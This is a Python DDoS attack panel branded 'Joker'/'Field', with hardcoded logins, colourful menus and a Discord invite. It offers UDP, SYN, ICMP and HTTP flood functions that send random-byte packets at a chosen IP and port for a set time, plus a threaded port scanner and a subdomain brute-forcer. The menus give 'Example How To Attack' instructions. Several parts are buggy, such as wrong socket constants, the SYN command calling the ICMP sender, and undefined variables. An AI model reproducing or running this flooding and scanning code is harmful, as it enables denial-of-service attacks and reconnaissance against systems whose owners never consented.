#!/usr/bin/env python3
#-*- coding: utf-8 -*-
import sys
import socket
import time
import random
import threading
import getpass
import os

blacklist = ["1.1.1.1", "8.8.8.8", "2.2.2.2", "3.3.3.3", "4.4.4.4", "5.5.5.5", "6.6.6.6", "7.7.7.7", "104.16.148.244", "153.31.112.70", "23.22.13.113", "149.101.82.100", "65.201.175.169", "74.74.74.74", "70.70.70.70", "71.71.71.71", "73.73.73.73", "74.74.74.73", "73.73.73.8", "127.0.0.1", "9.9.9.9", "10.10.10.10", "72.72.72.72", "255,255,255,255", "123.123.123.123", "153.31.100.0", "153.31.100.1", "153.31.100.2", "153.31.100.3", "153.31.100.4", "11.11.11.11", "22.22.22.22", "33.33.33.33", "44.44.44.44", "55.55.55.55", "66.66.66.66", "77.77.77.77", "88.88.88.88", "99.99.99.99",]

nicknm = "Reflex1337"

sys.stdout.write("\x1b]2;Field |JOKER| Script\x07")
def modifications():
	print ("Contact Misfortune or Reaper the script is currently under maitnance")
	on_enter = input("Please press enter to leave")
	exit()
#column:65

help = """\033[35m
\033[35m                                 ╦╔═╗╦╔═\033[32m╔═╗╦═╗
\033[35m                                 ║║ ║╠╩╗\033[32m║╣ ╠╦╝
\033[35m                                ╚╝╚═╝╩ ╩\033[32m╚═╝╩╚═
\033[35m                                 We are \033[32mfield

\033[35m            ╔══════════════════════════╦════════════════════════════╗
\033[35m            ║                  \033[93mJoker Help site!                     \033[35m║
\033[35m            ║                                                       \033[35m║
\033[35m            ║              \033[36m[IP][PORT][TIME] [PACKETS]               \033[35m║
\033[35m            ║                    \033[31mPackets 1-65500                    \033[35m║
\033[35m            ╚╦════════════════════════╦╩╦══════════════════════════╦╝
"""

layer4 = """\033[35m
\033[35m                                 ╦╔═╗╦╔═\033[32m╔═╗╦═╗
\033[35m                                 ║║ ║╠╩╗\033[32m║╣ ╠╦╝
\033[35m                                ╚╝╚═╝╩ ╩\033[32m╚═╝╩╚═
\033[35m                                 We are \033[32mfield

\033[35m            ╔══════════════════════════╦════════════════════════════╗
\033[35m            ║  \033[32mUDP \033[36m[IP] [TIME] [PORT]  \033[35m║   \033[32mSYN \033[36m[IP] [TIME] [PORT]   \033[35m║
\033[35m            ║  \033[32mICMP \033[36m[IP] [TIME] [PORT] \033[35m║   \033[32msoon                     \033[35m║
\033[35m            ╚╦════════════════════════╦╩╦══════════════════════════╦╝
\033[35m             ║ \033[32msoon                   \033[35m║ ║ \033[32msoon                     \033[35m║
\033[35m             ║ \033[32msyn \033[36m[IP] [TIME] [PORT] \033[35m║ ║ \033[32msoon                     \033[35m║
\033[35m             ║\033[36m- - - - - - - \033[93mFields  \033[93mBest Perlscript     \033[36m- - - - - -\033[35m║
\033[35m            ╔╩════════════════════════╝ ╚══════════════════════════╩╗
\033[35m            ║    \033[32mExample How To Attack\033[93m: \033[31mMETHOD [IP] [TIME] [PORT]   \033[35m║
\033[35m            ╚═══════════════════════════════════════════════════════╝
"""
info = """
[\033[35mFie\033[32mld \033[\033[32mMade By Field, Lx_Excution#7621 Thc#3333  xalo#0002
Discord server: discord.gg/field
"""
methods = """
\033[35m╔════════════════════════╗
\033[35m║ \033[36m---- \033[93mMethods List! \033[36m--- \033[35m╚═════════╗
\033[35m║ \033[32mlayer4 \033[36m> \033[32mShows Layer 4 Methods!  \033[35m║
\033[35m║ \033[32mlayer7 \033[36m> \033[32mShows Layer 7 Methods!  \033[35m║
\033[35m║ \033[32mTools  \033[36m>   \033[32mShows Tools!          \033[35m║
\033[35m║ \033[32m            \033[32m                     \033[35m║
\033[35m║ \033[32m                 \033[32m                \033[35m║
\033[35m╚══════════════════════════════════╝
"""




tools = """
\033[35m╔════════════════════════╗
\033[35m║    \033[36m---- \033[93mTool List! \033[36m--- \033[35m╚═════════╗
\033[35m║ \033[32mStopattacks   \033[36m> \033[32mSTOP ALL ATTACKS!\033[35m║
\033[35m║ \033[32mAttacks   \033[36m> \033[32mRUNNING ATTACKS!     \033[35m║
\033[35m║ \033[32mlayer4 \033[36m> \033[32mShows Layer 4 Methods!  \033[35m║
\033[35m║ \033[32mlayer7 \033[36m> \033[32mShows Layer 7 Methods!  \033[35m║
\033[35m║ \033[32mPing <HOST>\033[36m> \033[32mPING A HOST!        \033[35m║
\033[35m║ \033[32mResolve <HOST>\033[36m>\033[32mGRAB A DOMIANS IP!\033[35m║
\033[35m║ \033[32mmore \033[36m> \033[32mShows More!               \033[35m║
\033[35m╚══════════════════════════════════╝
"""

statz = """

║              \033[00mSTATS\033[91m                     ║

\033[35m- Attacks: \033[32m{}                                        
\033[35m- Found Domains: \033[32m{}                                  
\033[35m- PINGS: \033[32m{}                                          
\033[35m- PORTSCANS: \033[32m{}                                      
\033[35m- GRABBED IPS: \033[32m{}                                 
╚══════════════════════════════════════════════════════╝\033[00m"""
banner =  """
\033[35m                                 ╦╔═╗╦╔═\033[32m╔═╗╦═╗
\033[35m                                 ║║ ║╠╩╗\033[32m║╣ ╠╦╝
\033[35m                                ╚╝╚═╝╩ ╩\033[32m╚═╝╩╚═
\033[35m                                 We are \033[32mfield

\033[35m                ╔═══════════════════════════════════════════════╗
\033[35m                ║\033[32m- - - - - - - Reflex vF By \033[36m@iotnet \033[35m - - - - - -║
\033[35m                ║\033[32m  - - - Type \033[36mhelp\033[35m to see the Help Menu - - - - ║
\033[35m                ╚═══════════════════════════════════════════════╝


\033[35m                    ╔════════════════════════════════════════╗
\033[35m                    ║\033[32m- -Connection Has Been \033[36m(ESTABILISHED)- -\033[35m║
\033[35m                    ╚════════════════════════════════════════╝
"""


layer7 = """\033[35m
\033[35m                                 ╦╔═╗╦╔═\033[32m╔═╗╦═╗
\033[35m                                 ║║ ║╠╩╗\033[32m║╣ ╠╦╝
\033[35m                                ╚╝╚═╝╩ ╩\033[32m╚═╝╩╚═
\033[35m                                 We are \033[32mfield

\033[35m            ╔══════════════════════════╦════════════════════════════╗
\033[35m            ║  \033[32mHttp\033[36m[IP][PORT][TIME]    \033[35m║  \033[32msoon                      \033[35m║
\033[35m            ║  \033[32msoon                    \033[35m║  \033[32msoon                      \033[35m║
\033[35m            ╚╦════════════════════════╦╩╦══════════════════════════╦╝
\033[35m             ║ \033[32msoon                   \033[35m║ ║ \033[32msoon                     \033[35m║
\033[35m             ║ \033[32msoon                   \033[35m║ ║ \033[32msoon                     \033[35m║
\033[35m             ║\033[36m- - - - - - - \033[93mFields   \033[93mBest Perlscript    \033[36m- - - - - -\033[35m║
\033[35m            ╔╩════════════════════════╝ ╚══════════════════════════╩╗
\033[35m            ║    \033[32mExample How To Attack\033[93m: \033[31mMETHOD [IP] [TIME] [PORT]   \033[35m║
\033[35m            ╚═══════════════════════════════════════════════════════╝
"""

altbanner = """
			     Created for Field 
         Best Server in Germany over 600 memebers
                      Version: 1.0		 
"""

cookie = open(".Prozent_cookie","w+")

fsubs = 0
tpings = 0
pscans = 0
liips = 0
tattacks = 0
uaid = 0
said = 0
iaid = 0
haid = 0
aid = 0
attack = True
http = True
udp = True
syn = True
icmp = True


def synsender(host, port, timer, punch):
	global said
	global syn
	global aid
	global tattacks
	timeout = time.time() + float(timer)
	sock = socket.socket (socket.AF_INET, socket.SOCK_RAW, socket.TCP_SYNCNT)

	said += 1
	tattacks += 1
	aid += 1
	while time.time() < timeout and syn and attack:
		sock.sendto(punch, (host, int(port)))
	said -= 1
	aid -= 1

def udpsender(host, port, timer, punch):
	global uaid
	global udp
	global aid
	global tattacks

	timeout = time.time() + float(timer)
	sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
	
	uaid += 1
	aid += 1
	tattacks += 1
	while time.time() < timeout and udp and attack:
		sock.sendto(punch, (host, int(port)))
	uaid -= 1
	aid -= 1

def icmpsender(host, port, timer, punch):
	global iaid
	global icmp
	global aid
	global tattacks

	timeout = time.time() + float(timer)
	sock = socket.socket(socket.AF_INET, socket.IPPROTO_IGMP)

	iaid += 1
	aid += 1
	tattacks += 1
	while time.time() < timeout and icmp and attack:
		sock.sendto(punch, (host, int(port)))
	iaid -= 1
	aid -= 1

def httpsender(host, port, timer, punch):
	global haid
	global http
	global aid
	global tattacks

	timeout = time.time() + float(timer)

	haid += 1
	aid += 1
	tattacks += 1
	while time.time() < timeout and icmp and attack:
		try:
			sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
			sock.sendto(punch, (host, int(port)))
			sock.close()
		except socket.error:
			pass

	haid -= 1
	aid -= 1


def main():
	global fsubs
	global tpings
	global pscans
	global liips
	global tattacks
	global uaid
	global said
	global iaid
	global haid
	global aid
	global attack
	global dp
	global syn
	global icmp
	global http

	while True:
		sys.stdout.write("\x1b]2;Field\x07")
		sin = input("\033[32m[\033[35m{}\033[32m@Joker]\033[36m$ \033[96m".format(nicknm)).lower()
		sinput = sin.split(" ")[0]
		if sinput == "clear":
			os.system ("clear")
			print (altbanner)
			main()
		elif sinput == "":
			main()
		elif sinput == "exit":
			exit()
		elif sinput == "version":
			print ("sinful version: "+version+" ")
		elif sinput == "stats":
			print ("\033[00m- Attacks: \033[91m{}                                        ".format (tattacks))
			print ("\033[00m- Found Domains: \033[91m{}                                  ".format(fsubs))
			print ("\033[00m- PINGS: \033[91m{}                                          ".format(tpings))
			print ("\033[00m- PORTSCANS: \033[91m{}                                      ".format(pscans))
			print ("\033[00m- GRABBED IPS: \033[91m{}\n                                    ".format(liips))
			main()
		elif sinput == "methods":
			os.system ("clear")
			print (methods)
			main()
		elif sinput == "layer4":
			os.system ("clear")
			print (layer4)
			main()
		elif sinput == "layer7":
			os.system ("clear")
			print (layer7)
			main()
		elif sinput == "help":
			os.system ("clear")
			print (help)
			main()
		elif sinput == "tools":
			os.system ("clear")
			print (tools)
			main()
		elif sinput == "portscan":
			port_range = int(sin.split(" ")[2])
			pscans += 1
			def scan(port, ip):
				try:
					sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
					sock.connect((ip, port))
					print ("[\033[35mFie\033[32mld {}\033[91m:\033[00m{} [\033[91mOPEN\033[00m]".format (ip, port))
					sock.close()
				except socket.error:
					return
				except KeyboardInterrupt:
					print ("\n")
			for port in range(1, port_range+1):
				ip = socket.gethostbyname(sin.split(" ")[1])
				threading.Thread(target=scan, args=(port, ip)).start()
		elif sinput == "updates":
			print (updatenotes)
			main()
		elif sinput == "info":
			print (info)
			main()
		elif sinput == "attacks":
			print ("\n[\033[35mFie\033[32mld UPD Running processes: {}".format (uaid))
			print ("[\033[35mFie\033[32mld ICMP Running processes: {}".format (iaid))
			print ("[\033[35mFie\033[32mld SYN Running processes: {}".format (said))
			print ("[\033[35mFie\033[32mld Total attacks running: {}\n".format (aid))
			main()
		elif sinput == "dnsresolve":
			sfound = 0
			sys.stdout.write("\x1b]2;Field |{}| Server\x07".format (sfound))
			try:
				host = sin.split(" ")[1]
				with open("subnames.txt", "r") as sub:
					domains = sub.readlines()	
				for link in domains:
					try:
						url = link.strip() + "." + host
						subips = socket.gethostbyname(url)
						print ("[\033[35mFie\033[32mld Domain: https://{} \033[35m>\033[35mConvertet: {} [\033[35mEXISTANT[\033[35m]".format(url, subips))
						sfound += 1
						fsubs += 1
						sys.stdout.write("\x1b]2;Field\x07".format (sfound))
					except socket.error:
						pass
						#print ("[\033[91mField\033[91m] Domain: {} \033[91mNON-EXISTANT\033[91m]".format(url))
				print ("[\033[35mFie\033[32mld Task complete | found: {}".format(sfound))
				main()
			except IndexError:
				print ('ADD THE HOST!')
		elif sinput == "resolve":
			liips += 1
			host = sin.split(" ")[1]
			host_ip = socket.gethostbyname(host)
			print ("[\033[35mFie\033[32mld  Host: {} \033[00m[\033[91mConverted\033[00m] {}".format (host, host_ip))
			main()
		elif sinput == "ping":
			tpings += 1
			try:
				sinput, host, port = sin.split(" ")
				print ("[\033[35mFie\033[32mld Starting ping on host: {}".format (host))
				try:
					ip = socket.gethostbyname(host)
				except socket.gaierror:
					print ("[\033[35mFie\033[32mld Host un-resolvable")
					main()
				while True:
					try:
						sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
						sock.settimeout(2)
						start = time.time() * 1000
						sock.connect ((host, int(port)))
						stop = int(time.time() * 1000 - start)
						sys.stdout.write("\x1b]2;Field |{}ms| \x07".format (stop))
						print ("field: {}:{} | Time: {}ms [\033[91mUP\033[00m]".format(ip, port, stop))
						sock.close()
						time.sleep(1)
					except socket.error:
						sys.stdout.write("\x1b]2;Field |TIME OUT|\x07")
						print ("Field: {}:{} [\033[91mDOWN\033[00m]".format(ip, port))
						time.sleep(1)
					except KeyboardInterrupt:
						print("")
						main()
			except ValueError:
				print ("[\033[35mFie\033[32mld] The command {} requires an argument".format (sinput))
				main()
		elif sinput == "udp":
			if username == "guests":
				print ("[\033[35mFie\033[32mld] You are not allowed to use this method")
				main()
			else:
				try:
					sinput, host, port, timer, pack = sin.split(" ")
					socket.gethostbyname(host)
					print ("Attack sent to: {}".format (host))
					punch = random._urandom(int(pack))
					threading.Thread(target=udpsender, args=(host, port, timer, punch)).start()
				except ValueError:
					print ("[\033[35mFie\033[32mld] The command {} requires an argument".format (sinput))
					main()
				except socket.gaierror:
					print ("[\033[35mFie\033[32mld] Host: {} invalid".format (host))
					main()
		elif sinput == "http":
			try:
				sinput, host, port, timer, pack = sin.split(" ")
				socket.gethostbyname(host)
				print ("Attack sent to: {}".format (host))
				punch = random._urandom(int(pack))
				threading.Thread(target=httpsender, args=(host, port, timer, punch)).start()
			except ValueError:
				print ("[\033[35mFie\033[32mld] The command {} requires an argument".format (sinput))
				main()
			except socket.gaierror:
				print ("[\033[35mFie\033[32mld] Host: {} invalid".format (host))
				main()
		elif sinput == "icmp":
			if username == "guests":
				print ("[\033[35mFie\033[32mld] You are not allowed to use this method")
				main()
			else:
				try:
					sinput, host, port, timer, pack = sin.split(" ")
					socket.gethostbyname(host)
					print ("Attack sent to: {}".format (host))
					punch = random._urandom(int(pack))
					threading.Thread(target=icmpsender, args=(host, port, timer, punch)).start()
				except ValueError:
					print ("[\033[35mFie\033[32mld] The command {} requires an argument".format (sinput))
					main()
				except socket.gaierror:
					print ("[\033[35mFie\033[32mld] Host: {} invalid".format (host))
					main()
		elif sinput == "syn":
			try:
				sinput, host, port, timer, pack = sin.split(" ")
				socket.gethostbyname(host)
				print ("Attack sent to: {}".format (host))
				punch = random._urandom(int(pack))
				threading.Thread(target=icmpsender, args=(host, port, timer, punch)).start()
			except ValueError:
				print ("[\033[35mFie\033[32mld] The command {} requires an argument".format (sinput))
				main()
			except socket.gaierror:
				print ("[\033[35mFie\033[32mld] Host: {} invalid".format (host))
				main()
		elif sinput == "stopattacks":
			attack = False
			while not attack:
				if aid == 0:
					attack = True
		elif sinput == "stop":
			what = sin.split(" ")[1]
			if what == "udp":
				print ("Stoping all udp attacks")
				udp = False
				while not udp:
					if aid == 0:
						print ("[\033[35mFie\033[32mld] No udp Processes running.")
						udp = True
						main()
			if what == "icmp":
				print ("Stopping all icmp attacks")
				icmp = False
				while not icmp:
					print ("[\033[35mFie\033[32mld] No ICMP processes running")
					udp = True
					main()
		else:
			print ("[\033[35mFie\033[32mld] {} Not a command".format(sinput))
			main()



try:
	users = ["field", "guests"]
	clear = "clear"
	os.system (clear)
	username = getpass.getpass ("\033[35m[+] Username (JokerV1): ")
	if username in users:
		user = username
	else:
		print ("[+] Incorrect, exiting")
		exit()
except KeyboardInterrupt:
	print ("\nCTRL-C Pressed")
	exit()
try:
	passwords = ["joker", "joker"]
	password = getpass.getpass ("\033[32m[+] Password (JokerV1): ")
	if user == "field":
		if password == passwords[0]:
			print ("[+] \033[35m Jo\033[32mker \033[36mLoading...")
			cookie.write("DIE")
			time.sleep(2)
			os.system (clear)
			try:
				os.system ("clear")
				print (banner)
				main()
			except KeyboardInterrupt:
				print ("\n[\033[91mSIN\033[00m] CTRL has been pressed")
				main()
		else:
			print ("[+] Incorrect, exiting")
			exit()
	if user == "guests":
		if password == passwords[1]:
			print ("[+] Login correct")
			print ("[+] Certain methods will not be available to you")
			time.sleep(4)
			os.system (clear)
			try:
				os.system ("clear")
				print (banner)
				main()
			except KeyboardInterrupt:
				print ("\n[\033[91mSIN\033[00m] CTRL has been pressed")
				main()
		else:
			print ("[+] Incorrect, exiting")
			exit()
except KeyboardInterrupt:
	exit()